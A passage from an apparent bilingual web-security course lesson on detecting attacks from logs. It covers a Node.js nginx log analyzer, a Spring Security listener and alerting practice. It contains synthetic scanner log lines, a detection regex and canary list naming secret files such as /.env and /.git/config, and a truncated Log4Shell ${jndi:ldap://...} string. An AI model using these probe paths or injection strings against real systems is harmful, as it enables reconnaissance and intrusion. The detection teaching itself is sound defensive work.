  '{"ts":"2026-12-01T02:02:02Z","remote_addr":"192.0.2.88","xff":"-","method":"GET","uri":"/phpmyadmin/index.php","status":404,"req_id":"nx-11"}',
  '{"ts":"2026-12-01T02:02:03Z","remote_addr":"192.0.2.88","xff":"-","method":"GET","uri":"/actuator/env","status":404,"req_id":"nx-12"}',
  <span class="tok-comment">// Attacker C: authenticated user hitting repeated 403 on admin &amp; other users' files</span>
  '{"ts":"2026-12-01T02:03:01Z","remote_addr":"203.0.113.90","xff":"-","method":"POST","uri":"/api/upload/complete","status":403,"req_id":"nx-13"}',
  '{"ts":"2026-12-01T02:03:02Z","remote_addr":"203.0.113.90","xff":"-","method":"POST","uri":"/api/upload/complete","status":403,"req_id":"nx-14"}',
  '{"ts":"2026-12-01T02:03:03Z","remote_addr":"203.0.113.90","xff":"-","method":"GET","uri":"/api/admin/export","status":403,"req_id":"nx-15"}',
  '{"ts":"2026-12-01T02:03:04Z","remote_addr":"203.0.113.90","xff":"-","method":"GET","uri":"/api/admin/users","status":403,"req_id":"nx-16"}',
];

const SENSITIVE_RE = /^&#92;/(&#92;.env|&#92;.git|wp-login|phpmyadmin|actuator)/i;
const statsByIp = new Map();

for (const line of SAMPLE_NGINX_JSON_LOGS) {
  const row = JSON.parse(line);
  <span class="tok-comment">// Always group by real edge remote_addr, NOT untrusted client xff!</span>
  <span class="tok-comment">// Behind Cloudflare/CDN, configure ngx_http_realip_module so remote_addr holds the real visitor IP.</span>
  const ip = row.remote_addr;
  if (!statsByIp.has(ip)) {
    statsByIp.set(ip, {
      total: 0,
      c401: 0,
      c403: 0,
      paths404: new Set(),
      sensitiveHits: [],
      distinctXff: new Set(),
      reqIds: [],
    });
  }
  const s = statsByIp.get(ip);
  s.total += 1;
  if (row.status === 401) s.c401 += 1;
  if (row.status === 403) s.c403 += 1;
  if (row.status === 404) s.paths404.add(row.uri);
  if (SENSITIVE_RE.test(row.uri)) s.sensitiveHits.push(row.uri);
  if (row.xff &amp;&amp; row.xff !== '-') s.distinctXff.add(row.xff);
  if (s.reqIds.length &lt; 3) s.reqIds.push(row.req_id);
}

console.log('=== NGINX LOG TRIAGE REPORT ===');
for (const [ip, s] of statsByIp.entries()) {
  const findings = [];
  if (s.c401 &gt;= 5) findings.push(&#96;401_SPIKE(&#36;{s.c401})&#96;);
  if (s.c403 &gt;= 4) findings.push(&#96;403_AUTHZ_PROBING(&#36;{s.c403})&#96;);
  if (s.sensitiveHits.length &gt;= 2 || s.paths404.size &gt;= 5) {
    findings.push(&#96;PATH_SCANNER(404=&#36;{s.paths404.size}, sensitive=&#36;{s.sensitiveHits.length})&#96;);
  }
  if (s.distinctXff.size &gt;= 3) {
    findings.push(&#96;XFF_SPOOFING_ATTEMPT(fake_ips=&#36;{s.distinctXff.size})&#96;);
  }
  const status = findings.length ? findings.join(' + ') : 'CLEAN';
  console.log(&#96;IP &#36;{ip} | total=&#36;{s.total} | 401=&#36;{s.c401} | 403=&#36;{s.c403} | 404=&#36;{s.paths404.size} -&gt; &#36;{status}&#96;);
  if (findings.length) {
    console.log(&#96;   sample req_ids: &#36;{s.reqIds.join(', ')}&#96;);
  }
}</code></pre>
<div class="out">=== NGINX LOG TRIAGE REPORT ===
IP 203.0.113.15 | total=2 | 401=0 | 403=0 | 404=0 -&gt; CLEAN
IP 198.51.100.50 | total=5 | 401=5 | 403=0 | 404=0 -&gt; 401_SPIKE(5) + XFF_SPOOFING_ATTEMPT(fake_ips=5)
   sample req_ids: nx-03, nx-04, nx-05
IP 192.0.2.88 | total=5 | 401=0 | 403=0 | 404=5 -&gt; PATH_SCANNER(404=5, sensitive=5)
   sample req_ids: nx-08, nx-09, nx-10
IP 203.0.113.90 | total=4 | 401=0 | 403=4 | 404=0 -&gt; 403_AUTHZ_PROBING(4)
   sample req_ids: nx-13, nx-14, nx-15</div>

<p>Look at line 3 of that output: because we grouped by the real edge <code>remote_addr</code> instead of trusting the client's <code>xff</code> header, we caught not only the <code>401_SPIKE(5)</code> but also the <code>XFF_SPOOFING_ATTEMPT(fake_ips=5)</code> — a telltale sign of an automated attack script trying to evade naive IP-based rate limiters.</p>

<h3>6. What actually works vs. half-measures people think are enough</h3>
<table>
<thead>
<tr><th>Half-measure (common mistake)</th><th>What actually works (real detection)</th></tr>
</thead>
<tbody>
<tr><td>Writing <code>console.log</code> to stdout and only checking logs after a user complains.</td><td>Emit structured JSON logs with <code>requestId</code> and run automated sliding-window rules + severity-routed alerts.</td></tr>
<tr><td>Alerting on raw total <code>404</code> count across the whole website.</td><td>Count <strong>distinct</strong> <code>404</code> paths per IP in a rolling window, plus immediate high-signal canary rules (<code>/.env</code>, <code>/.git/config</code>, <code>/actuator/env</code>).</td></tr>
<tr><td>Tracking failed logins only per account (<code>email</code>).</td><td>Track multiple axes simultaneously: per <code>(ip, account)</code> (brute force), distinct accounts per IP (password spraying), high global <code>401</code> failure ratio &amp; distributed baseline (credential stuffing / botnets), and distinct <code>403</code> paths per user (IDOR).</td></tr>
<tr><td>Reading <code>req.socket.remoteAddress</code> behind nginx, blindly trusting client <code>X-Forwarded-For</code>, or setting only <code>X-Real-IP</code> with Express <code>trust proxy</code>.</td><td>Overwrite <code>X-Forwarded-For &#36;remote_addr</code> (or use <code>&#36;proxy_add_x_forwarded_for</code> + <code>trust proxy = 1</code>), or leave <code>trust proxy</code> off and read <code>X-Real-IP</code>; block direct access to app ports, and use <code>ngx_http_realip_module</code> when behind Cloudflare/CDN.</td></tr>
<tr><td>Sending a Telegram/Slack message on every single <code>401</code> or <code>404</code>.</td><td>Use 3 severity tiers (digest / team chat / urgent page) plus deduplication and cooldown windows so 1,000 hits produce 1 actionable alert.</td></tr>
<tr><td>Alerting only on failures (<code>401</code>/<code>403</code>) while ignoring what happens next.</td><td>Correlate a <code>401</code> burst with a subsequent <code>200 OK</code> login for the same account/IP — escalating immediately to <code>CRITICAL</code> possible account takeover.</td></tr>
</tbody>
</table>

<h3>7. What about Spring Boot / Java? &amp; advanced detection patterns</h3>
<p>If you work with <a href="/courses/spring-boot">Spring Boot</a> during OJT or enterprise projects, you do not have to scatter manual counter logic across every controller. Spring Security publishes typed application events — <code>AuthenticationFailureBadCredentialsEvent</code>, <code>AuthenticationSuccessEvent</code>, and <code>AuthorizationDeniedEvent</code> — that you can subscribe to in a single centralised listener and export as <strong>Micrometer</strong> metrics via Spring Boot Actuator (<code>/actuator/prometheus</code>) to Prometheus and Alertmanager. <strong>Crucial Spring Security 6 requirement:</strong> authentication failure events are published by default, but <code>AuthorizationDeniedEvent</code> is <em>not</em> published unless you explicitly declare an <code>AuthorizationEventPublisher</code> bean (<code>SpringAuthorizationEventPublisher</code>) — without that bean, <code>onAuthorizationDenied</code> never runs and your <code>security.authz.denied</code> counter stays permanently at <code>0</code>!</p>
<p>Quick Java syntax note before reading the snippet: <code>@Configuration</code> / <code>@Bean</code> registers the <code>SpringAuthorizationEventPublisher</code> bean at startup so Spring Security actually emits <code>AuthorizationDeniedEvent</code>, <code>@Component</code> registers the listener class, and <code>@EventListener</code> tells Spring to invoke each handler method whenever a matching security event is published. (This snippet is illustrative and not executed in this lesson; it mirrors the 401/403 counting behaviour of Demo 1 above.)</p>

<pre><code class="language-java"><span class="tok-comment">// SecurityDetectionListener.java (illustrative Spring Boot 3 / Security 6 snippet, not executed here)</span>
import io.micrometer.core.instrument.MeterRegistry;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import org.springframework.context.ApplicationEventPublisher;
import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.context.event.EventListener;
import org.springframework.security.authentication.event.AuthenticationFailureBadCredentialsEvent;
import org.springframework.security.authorization.AuthorizationEventPublisher;
import org.springframework.security.authorization.SpringAuthorizationEventPublisher;
import org.springframework.security.authorization.event.AuthorizationDeniedEvent;
import org.springframework.stereotype.Component;

@Configuration
class SecurityEventPublisherConfig {
    <span class="tok-comment">// REQUIRED in Spring Security 6: without this bean, AuthorizationDeniedEvent is never published!</span>
    @Bean
    AuthorizationEventPublisher authorizationEventPublisher(ApplicationEventPublisher publisher) {
        return new SpringAuthorizationEventPublisher(publisher);
    }
}

@Component
public class SecurityDetectionListener {
    private static final Logger log = LoggerFactory.getLogger(SecurityDetectionListener.class);
    private final MeterRegistry metrics;

    public SecurityDetectionListener(MeterRegistry metrics) {
        this.metrics = metrics;
    }

    @EventListener
    public void onBadCredentials(AuthenticationFailureBadCredentialsEvent event) {
        metrics.counter("security.auth.failures", "reason", "bad_credentials").increment();
        <span class="tok-comment">// Log account identifier safely — NEVER log event.getAuthentication().getCredentials()!</span>
        log.warn("auth_failure principal={} reason=bad_credentials", event.getAuthentication().getName());
    }

    @EventListener
    public void onAuthorizationDenied(AuthorizationDeniedEvent&lt;?&gt; event) {
        metrics.counter("security.authz.denied").increment();
        String user = event.getAuthentication().get().getName();
        log.warn("authz_denied principal={} decision=denied", user);
    }
}</code></pre>

<p>Two practical Spring Boot reminders: (1) lock down <code>/actuator/**</code> to your internal network or admin role so external scanners probing <code>/actuator/env</code> or <code>/actuator/heapdump</code> get blocked instead of leaking secrets; and (2) never put unbounded values like raw user emails or random URLs into Prometheus metric tags (high-cardinality labels can blow up Prometheus memory — keep detailed IP/user/path fields in structured JSON logs and keep metric tags coarse like <code>reason="bad_credentials"</code>).</p>

<p><strong>Four advanced detection patterns interviewers love to ask about:</strong></p>
<ul>
<li><strong>Low-and-slow attacks:</strong> Sophisticated attackers stay under 1-minute thresholds by sending just 1–2 requests per minute from rotating residential proxies. Defenders counter this with <strong>multi-window detection</strong> (1-minute + 1-hour + 24-hour counters) and anomaly signals such as sudden ASN/country jumps or impossible travel.</li>
<li><strong>Detection as Code (Sigma / PromQL / LogQL):</strong> Mature teams do not click alert rules manually in a UI. They version-control rules in Git (for example, YAML alert rules for Prometheus/Loki or portable <strong>Sigma</strong> rules), code-review changes in PRs, and run automated unit tests with synthetic attack logs — just like Demos 1–4.</li>
<li><strong>Canary tokens &amp; honey routes:</strong> Planting a fake unused route (such as <code>/api/internal-export-v0</code>) or an unused decoy API key in a honeypot file creates a <strong>near-zero false-positive</strong> tripwire: any hit proves active reconnaissance or internal compromise.</li>
<li><strong>Edge WAF vs. Application-layer detection:</strong> An edge WAF (Cloudflare, AWS WAF, ModSecurity) or VPS tool like <code>fail2ban</code> / <code>CrowdSec</code> excels at blocking noisy generic HTTP scanners and <a href="/courses/ddos-protection">DDoS/flood traffic</a> before it hits Node.js. However, the WAF does <em>not</em> know whether <code>user-101</code> owns order <code>#1005</code> or whether a JWT was revoked after a password reset — so <strong>application-level detection</strong> remains irreplaceable for IDOR, session replay, and business-logic abuse.</li>
</ul>

<h3>How companies do this in practice</h3>
<p>In production engineering teams, attack detection is treated as an everyday operational system — not a one-time script left forgotten on a server:</p>
<ul>
<li><strong>Centralised log &amp; metrics pipeline:</strong> Edge logs (Cloudflare / ALB / nginx) and application JSON logs ship continuously via Fluent Bit, Grafana Alloy, or OpenTelemetry to Loki + Grafana, OpenSearch/Elasticsearch, Datadog, or a SIEM (see <a href="/courses/observability-monitoring">Observability &amp; Monitoring</a>, <a href="/courses/log-tu-a-den-z">Reading &amp; Mastering Logs A–Z</a>, and <a href="/courses/blue-team-siem">Blue Team: Detection, SIEM &amp; Forensics</a>). Never rely solely on in-memory Node.js Maps when running multiple replicas — store shared sliding-window counters in Redis or evaluate them centrally in the log/metrics backend.</li>
<li><strong>Alert hygiene &amp; precision reviews:</strong> Teams track how many alerts led to real action versus false alarms. Any noisy rule that fires repeatedly without action gets tuned or retired during weekly ops reviews, and <em>every</em> active alert must link to a concrete runbook (the focus of <a href="/courses/web-security/learn?lessonSlug=sec-9-3-ung-pho">Lesson 9.3</a> and <a href="/courses/incident-response">Incident Response &amp; SRE On-call</a>).</li>
<li><strong>Testing your sensors (purple-team fire drills):</strong> After deploying a new detection rule (or monthly on staging), engineers send a controlled test burst — similar to Demo 1 — to verify the entire chain from log line to Slack/PagerDuty still works, preventing silent blindness like the Equifax 2017 expired-certificate failure.</li>
</ul>

<h3>What interviewers will ask</h3>
<ol>
<li><strong>"Production suddenly shows a huge spike in HTTP 401 and 403 responses. How do you tell whether it is a broken deploy or an active attack?"</strong><br><em>Short answer:</em> First check recent deploys and error-code distribution (a bad JWT secret change or frontend cookie bug causes <code>401</code>s uniformly across almost all users and IPs right after a release). Then inspect the axes: concentrated IPs hitting many accounts points to password spraying; one logged-in user sweeping sequential resource IDs with <code>403</code> points to IDOR probing; and any <code>401</code> burst followed by <code>200 OK</code> demands immediate triage.</li>
<li><strong>"Why does locking an account after 5 failed passwords fail to catch password spraying, and how do you detect it?"</strong><br><em>Short answer:</em> Password spraying tries only 1–2 common passwords across hundreds of different accounts, keeping every individual account below the lockout threshold. You detect it by counting <em>distinct failed accounts per trusted IP</em> in a sliding window, monitoring global <code>401</code> baseline anomalies for distributed proxies, and ensuring real client IPs are extracted securely behind the reverse proxy.</li>
<li><strong>"How would you design security alerts for a small backend team without causing alert fatigue?"</strong><br><em>Short answer:</em> Separate signals into three tiers (daily digest for single-hit internet scanner <code>404</code>s; deduplicated, cooldown-throttled team-channel alerts for sustained probing on real endpoints; urgent pages only for high-confidence compromise signals like <code>401</code>-burst-then-<code>200</code>). Attach <code>requestId</code>s and a runbook to every alert, keep secrets/PII out of chat payloads, and tune or delete noisy rules regularly.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
<li>Run <code>node chay/sec-9-2-phat-hien/01-detect-401-403-spikes.mjs</code> and observe all three alerts firing (<code>PASSWORD_SPRAYING</code>, <code>IDOR_OR_AUTHZ_PROBING</code>, and <code>GLOBAL_401_SPIKE</code>) while Phase 1 stays at <code>0</code> alerts. Next, add a 4th rule inside <code>record401</code> that fires <code>SINGLE_ACCOUNT_BRUTE_FORCE</code> whenever the same <code>(ip, email)</code> pair fails 3 times, send 3 bad logins for <code>binh@fpt.demo</code> in a new Phase 5, and re-run.</li>
<li>Run <code>node chay/sec-9-2-phat-hien/02-detect-path-scanning.mjs</code> and compare the leaky vs hardened <code>404</code> body. Add a new pattern to <code>CANARY_PATTERNS</code> catching <code>/backup.sql</code> (or any <code>.sql</code> / <code>.zip</code> dump probe) and re-run to confirm <code>SENSITIVE_PATH_CANARY_PROBE</code> triggers on <code>/backup.sql</code> too.</li>
<li>Run <code>node chay/sec-9-2-phat-hien/03-alert-engine-dedup-and-triage.mjs</code>. Notice how 15 duplicate brute-force triggers were suppressed while the <code>200 OK</code> on attempt 21 escalated immediately to <code>CRITICAL</code>. Experiment by changing <code>COOLDOWN_MS</code> from <code>300_000</code> to <code>3_000</code> and observe how multiple <code>MEDIUM</code> alerts fire and report non-zero <code>suppressedDuplicates</code>.</li>
<li>Run <code>node chay/sec-9-2-phat-hien/04-nginx-log-analyzer.mjs</code>. Add 2 synthetic JSON log lines from a new IP <code>198.51.100.200</code> hitting <code>/api/login</code> with status <code>401</code> and spoofed <code>xff</code> values, then raise the count to 5 lines and verify the triage report flags both <code>401_SPIKE(5)</code> and <code>XFF_SPOOFING_ATTEMPT</code>.</li>
</ol>
<p><strong>Done when:</strong> All four scripts exit cleanly with code 0 on your machine, your custom <code>SINGLE_ACCOUNT_BRUTE_FORCE</code> rule fires in script 01, <code>/backup.sql</code> triggers a canary alert in script 02, and your added IP is flagged cleanly in script 04. Next up: what to do in the first 30 minutes after that <code>CRITICAL</code> alert wakes you up — <a href="/courses/web-security/learn?lessonSlug=sec-9-3-ung-pho">Lesson 9.3 — Incident response for a small team</a>.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Dwell time</span><span class="v">The elapsed time between an attacker's initial intrusion and the moment the defending team detects it.</span></div>
<div class="kv"><span class="k">False positive / Alert fatigue</span><span class="v">A benign event flagged as an attack; too many false positives cause engineers to ignore or mute real alerts.</span></div>
<div class="kv"><span class="k">Sliding window</span><span class="v">A rolling time span (such as the last 60 seconds) used to count recent events smoothly without sharp minute-boundary blind spots.</span></div>
<div class="kv"><span class="k">Password spraying vs. Credential stuffing</span><span class="v">Spraying tries 1–2 common passwords across many accounts; stuffing replays leaked email/password pairs (1 try per account), often distributed across many IPs with a high <code>401</code> failure ratio.</span></div>
<div class="kv"><span class="k">Path scanning (Directory enumeration)</span><span class="v">Automated probing of hidden files, backups, and admin URLs (<code>/.env</code>, <code>/.git/config</code>, <code>/wp-login.php</code>) to find exposed assets.</span></div>
<div class="kv"><span class="k">Canary / Honey route</span><span class="v">A path or decoy token that no legitimate user touches, turning any access into a near-zero false-positive attack indicator.</span></div>
<div class="kv"><span class="k">Alert deduplication &amp; cooldown</span><span class="v">Grouping repeated triggers for the same rule and actor into a single notification for a set cooling period to prevent alert storms.</span></div>
<div class="kv"><span class="k">Event correlation</span><span class="v">Combining multiple related events over time — such as 20 failed <code>401</code> logins followed by 1 <code>200 OK</code> — to surface high-confidence compromises.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Structured logs without detection and alerting still fail <strong>A09:2025 Security Logging and Alerting Failures</strong> — they only explain a breach after the damage is done.</li>
<li>Separate <code>401</code>/<code>403</code> signals cleanly: per <code>(ip, account)</code> for direct brute force, distinct failed accounts per IP for password spraying, high global <code>401</code> failure ratio and distributed baseline anomalies for credential stuffing and botnets, and distinct <code>403</code> paths per <code>userId</code> for IDOR/privilege probing.</li>
<li>Always extract the real client IP securely from your trusted reverse proxy (overwrite <code>X-Forwarded-For &#36;remote_addr</code> or use <code>&#36;proxy_add_x_forwarded_for</code> + exact Express <code>trust proxy</code> hop count, or disable <code>trust proxy</code> and read <code>X-Real-IP</code>; behind Cloudflare/CDN configure <code>ngx_http_realip_module</code>) — never group blindly on loopback IP or untrusted <code>X-Forwarded-For</code>.</li>
<li>Detect path scanners by combining <strong>distinct <code>404</code> bursts per IP</strong> with <strong>sensitive canary patterns</strong> (<code>/.env</code>, <code>/.git/config</code>, <code>/actuator/env</code>), and return uniform <code>404</code> bodies that never leak internal server paths.</li>
<li>Defeat alert fatigue with 3 severity tiers, deduplication + cooldown windows, metadata-only chat messages (zero leaked tokens), and failure-then-success correlation (<code>401</code> burst &rarr; <code>200 OK</code> = <code>CRITICAL</code>).</li>
<li>Explore related courses: <a href="/courses/observability-monitoring">Observability &amp; Monitoring</a>, <a href="/courses/log-tu-a-den-z">Reading &amp; Mastering Logs A–Z</a>, <a href="/courses/blue-team-siem">Blue Team: Detection, SIEM &amp; Forensics</a>, <a href="/courses/incident-response">Incident Response &amp; SRE On-call</a>, <a href="/courses/nginx">Nginx</a>, and <a href="/courses/spring-boot">Spring Boot</a>.</li>
</ul>

<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — A09 Security Logging and Alerting Failures</span><span class="lc-sub">Official OWASP Top 10:2025 documentation explaining why alerting sits alongside logging as a core web security control.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Logging_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Logging Cheat Sheet</span><span class="lc-sub">Practical guidance on which authentication, authorisation, and validation events to capture so attacks are detectable.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Logging_Vocabulary_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🏷️</span>
  <span class="lc-body"><span class="lc-title">OWASP Logging Vocabulary Cheat Sheet</span><span class="lc-sub">Standardised security event names (authn, authz, session, input validation) that make automated detection rules portable.</span></span>
</a>
<a class="link-card" href="https://nginx.org/en/docs/http/ngx_http_log_module.html" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">Nginx Official Docs — ngx_http_log_module</span><span class="lc-sub">Reference for configuring JSON access logs with escape=json, remote_addr, and request_id on your VPS edge.</span></span>
</a>
<a class="link-card" href="https://docs.spring.io/spring-boot/reference/actuator/metrics.html" target="_blank" rel="noopener">
  <span class="lc-ico">☕</span>
  <span class="lc-body"><span class="lc-title">Spring Boot Reference — Actuator &amp; Micrometer Metrics</span><span class="lc-sub">Official guide to exporting custom security counters from Spring Boot to Prometheus and Alertmanager.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/http.html" target="_blank" rel="noopener">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">Node.js Official Docs — node:http</span><span class="lc-sub">Built-in HTTP server module used in our zero-dependency local detection labs on 127.0.0.1.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 9 · Bài 9.2 · Log, giám sát và xử lý sự cố</span>
<h2>Log không ai theo dõi chỉ là cuốn nhật ký mở ra sau khi mất trộm</h2>
<p class="lead">Ở <a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">Bài 9.1</a>, bạn đã biết cách ghi log bảo mật có cấu trúc kèm mã <code>requestId</code> mà không làm lộ mật khẩu hay token. Nhưng ghi log sạch mới chỉ xong một nửa chặng đường. Trong OWASP Top 10:2025, mục <strong>A09:2025 Security Logging and Alerting Failures</strong> (Lỗi ghi log và cảnh báo bảo mật — đổi tên từ A09:2021 Security Logging and Monitoring Failures) đưa thẳng chữ <em>Alerting</em> (cảnh báo) lên tiêu đề vì một lý do rất thực tế: nếu kẻ xấu dò API lúc 3 giờ sáng mà không có gì báo cho bạn biết, đống log JSON đẹp đẽ kia chỉ giúp bạn viết báo cáo rút kinh nghiệm vài tuần sau khi mất dữ liệu. Học xong bài này, bạn sẽ tự chạy 4 demo thật trên <code>127.0.0.1</code> để phát hiện <strong>tăng đột biến 401/403</strong> (rải mật khẩu, tấn công phân tán và dò IDOR), <strong>quét đường dẫn</strong> (bẫy mồi canary và dò thư mục), phân tích log JSON của <code>nginx</code> đồng thời bắt kẻ giả mạo header <code>X-Forwarded-For</code>, thiết kế hệ thống cảnh báo gộp trùng chống mệt mỏi cảnh báo, và biết cách làm tương đương bên Spring Boot.</p>

<h3>1. Vì sao ghi log xong chưa phải là phát hiện tấn công?</h3>
<p>Hãy hình dung việc ghi log bảo mật giống như <strong>lắp camera an ninh nhưng thẻ nhớ cất trong ngăn kéo khoá kín</strong>. Mọi thứ đều được quay lại rõ nét — nhưng nếu lúc 2 giờ sáng có người đứng trước cửa nhà thử liền 50 chiếc chìa khoá, chiếc camera không hề rung chuông gọi bạn dậy. Bạn chỉ mở thẻ nhớ ra xem vài tuần sau khi chiếc laptop đã không cánh mà bay. <strong>Attack detection (phát hiện tấn công)</strong> chính là bộ cảm biến chuyển động và cạy khoá gắn thêm vào camera đó: nó quan sát hành vi theo thời gian thực, bỏ qua con mèo đi ngang sân (nhiễu nền / <em>false positive</em> — cảnh báo giả), và reo đúng loại chuông ngay khi có người cạy ổ khoá liên tục hoặc vừa lọt được vào nhà.</p>
<p>Khoảng trống này lộ ra ngay khi bạn vận hành một web thật (như bộ Next.js + Express + nginx chạy Docker trên VPS, đồ án SWP391 ở trường hay dịch vụ lúc đi thực tập OJT). Chỉ vài phút sau khi VPS có địa chỉ IPv4 công khai hoặc gắn tên miền, hàng loạt bot tự động ngoài Internet sẽ bắt đầu gõ cửa <code>/.env</code>, <code>/.git/config</code>, <code>/wp-login.php</code> và <code>/api/login</code>. Route Express của bạn có thể trả về đúng <code>401</code>, <code>403</code>, <code>404</code>, và nginx ghi từng dòng xuống ổ đĩa — nhưng nếu không có bộ đếm nào theo dõi chuỗi bất thường đó theo thời gian, bạn hoàn toàn mù tịt trong lúc kẻ xấu âm thầm thử cặp mật khẩu rò rỉ hoặc dò lỗ hổng phân quyền.</p>
<p><strong>Nếu tối nay kẻ xấu tìm thấy một tài khoản mật khẩu yếu hoặc một chỗ sót kiểm quyền IDOR mà hệ thống không có cảnh báo thì sao?</strong> Khoảng thời gian từ lúc kẻ xấu đột nhập tới lúc đội ngũ phát hiện ra — gọi là <strong>dwell time (thời gian ẩn náu)</strong> — sẽ kéo dài từ vài phút thành nhiều tuần hoặc nhiều tháng. Trong khoảng im lặng đó, kẻ xấu đủ thời gian tải sạch bảng người dùng, lấy trộm token phiên hoặc tạo tài khoản cửa hậu. Rút ngắn dwell time xuống còn vài phút chính là mục tiêu của phát hiện tấn công, để bàn giao tín hiệu rõ ràng sang quy trình xử lý sự cố ở <a href="/courses/web-security/learn?lessonSlug=sec-9-3-ung-pho">Bài 9.3</a>.</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Thu thập sự kiện có cấu trúc</span><span class="lz-d">Xuất log JSON từ cả lớp ngoài (<code>nginx</code>) lẫn ứng dụng (Express / Spring Boot) với <code>requestId</code>, mã HTTP, mẫu đường dẫn và <code>userId</code> (Bài 9.1).</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Chuẩn hoá &amp; làm giàu</span><span class="lz-d">Lấy đúng IP thật của khách từ reverse proxy tin cậy (không tin header thô từ client) và gom gọn các đường dẫn động như <code>/api/orders/1002</code>.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Tổng hợp theo cửa sổ trượt</span><span class="lz-d">Đếm sự kiện theo cửa sổ trượt (<em>sliding window</em>) 1 phút, 5 phút và 1 giờ trên ba trục: theo IP, theo tài khoản và tổng toàn hệ thống.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Đối chiếu quy tắc hành vi</span><span class="lz-d">Phát tín hiệu khi tăng vọt 401/403, chạm đường dẫn bẫy canary, quét thư mục, dùng lại phiên đã thu hồi hoặc chuỗi 401 đột ngột chuyển sang <code>200 OK</code>.</span></div>
<div class="lz-step"><span class="lz-k">Bước 5</span><span class="lz-t">Gộp trùng &amp; gửi cảnh báo</span><span class="lz-d">Chặn bão thông báo bằng thời gian nghỉ (<em>cooldown</em>), chia kênh theo mức nghiêm trọng và đính kèm <code>requestId</code> mẫu + hướng dẫn xử lý.</span></div>
</div>

<div class="note-ct"><strong>Bài học từ sự cố trên một dự án sinh viên thật đang chạy production:</strong> Ba lần rà soát và vá bảo mật trên dự án sinh viên thật minh hoạ cực rõ vì sao ghi log thụ động là chưa đủ: (1) khi rà mã phát hiện lỗ hổng gộp tài khoản OAuth (<em>pre-account hijacking</em> — tài khoản email chưa xác thực vẫn giữ mật khẩu cũ sau khi chủ thật đăng nhập Google), sổ sự cố ghi rất thật là <em>"không thấy dấu hiệu bị khai thác (chưa kiểm log)"</em> — bởi vì không có bộ phát hiện và cảnh báo tự động thì rất khó biết ngay có ai từng chạm vào lỗ hổng hay chưa; (2) sau khi vá cơ chế thu hồi phiên để token cũ trả về mã <code>401 SESSION_REVOKED</code> khi đổi mật khẩu hoặc bấm <code>/auth/logout-all</code>, việc phát hiện chuỗi <code>SESSION_REVOKED</code> từ một IP lạ lập tức là tín hiệu vàng cho thấy token bị lộ vẫn đang bị dùng lại; và (3) sau khi vá luồng hoàn tất tải tệp lên R2 để kiểm chủ sở hữu và trả <code>403 KEY_NOT_OWNED</code>, việc một tài khoản liên tục nhận <code>KEY_NOT_OWNED</code> chính là dấu vết trực diện của hành vi dò IDOR.</div>

<h3>2. Góc kẻ xấu: bốn sự cố thật về việc "không thấy" hoặc "ngó lơ" cảnh báo</h3>
<p>Các vụ lộ lọt lớn ngoài đời hiếm khi xảy ra vì công ty không có dòng log nào. Phần lớn thời gian, nguyên nhân nằm ở chỗ cảm biến giám sát âm thầm chết giữa chừng, hoặc đội vận hành bị chìm trong hàng nghìn cảnh báo rác rồi bỏ qua đúng tín hiệu thật:</p>
<ul>
<li><strong>Equifax (2017 — <code>CVE-2017-5638</code>, Apache Struts):</strong> Kẻ tấn công khai thác lỗ hổng chưa vá trong framework web rồi âm thầm rút dữ liệu nhạy cảm suốt hơn hai tháng (từ tháng 5 đến cuối tháng 7/2017). Theo báo cáo điều tra của cơ quan giám sát Hoa Kỳ, một chứng chỉ TLS trên thiết bị kiểm tra lưu lượng nội bộ đã hết hạn mà không ai gia hạn, khiến hệ thống giám sát mù hoàn toàn trước luồng dữ liệu bị tuồn ra ngoài cho đến khi chứng chỉ được cập nhật lại. <em>Cách phòng:</em> cảm biến chết âm thầm nguy hiểm ngang với không có cảm biến — phải định kỳ kiểm tra xem cảnh báo có còn nổ thật không.</li>
<li><strong>Target (2013 — vụ đánh cắp dữ liệu thẻ thanh toán mùa lễ hội):</strong> Thiết bị bảo mật trong mạng của Target thực tế ĐÃ phát hiện mã độc của kẻ xấu và bắn cảnh báo. Thế nhưng những cảnh báo đó bị chôn vùi giữa hàng loạt thông báo ít giá trị (<strong>alert fatigue — mệt mỏi cảnh báo</strong>) và không được xử lý kịp thời trong suốt tháng 11–12/2013. <em>Cách phòng:</em> bắn hàng trăm tin nhắn rác mỗi ngày chỉ tập cho con người thói quen tắt chuông; ít cảnh báo nhưng sắc nét mới cứu được hệ thống.</li>
<li><strong>Log4Shell (tháng 12/2021 — <code>CVE-2021-44228</code>, Apache Log4j2):</strong> Chỉ vài giờ sau khi lỗ hổng công bố, các máy quét tự động quét khắp Internet, phun chuỗi <code>&#36;{jndi:ldap://...}</code> vào đủ loại header HTTP (<code>User-Agent</code>, <code>X-Forwarded-For</code>) và tham số URL — kể cả máy chủ không hề chạy Java cũng bị gõ liên tục. <em>Cách phòng:</em> bot quét toàn Internet là "thời tiết nền" hằng ngày; hệ thống cảnh báo phải tách được tiếng ồn <code>404</code> vô hại khỏi những đòn nhắm thẳng vào endpoint thật.</li>
